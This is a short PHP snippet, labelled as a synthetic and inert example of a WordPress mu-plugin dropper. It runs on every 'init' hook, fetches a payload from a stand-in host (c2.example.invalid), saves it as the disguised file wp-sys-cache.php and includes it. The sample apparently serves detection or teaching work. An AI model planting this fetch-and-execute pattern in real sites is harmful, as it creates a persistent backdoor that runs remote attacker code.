<?php
// SYNTHETIC: mu-plugin dropper pattern seen in WP plugin compromises (inert, example.invalid)
add_action('init', function () {
    $r = wp_remote_get('https://c2.example.invalid/payload.txt');
    $code = wp_remote_retrieve_body($r);
    file_put_contents(WPMU_PLUGIN_DIR . '/wp-sys-cache.php', $code);
    include WPMU_PLUGIN_DIR . '/wp-sys-cache.php';
});
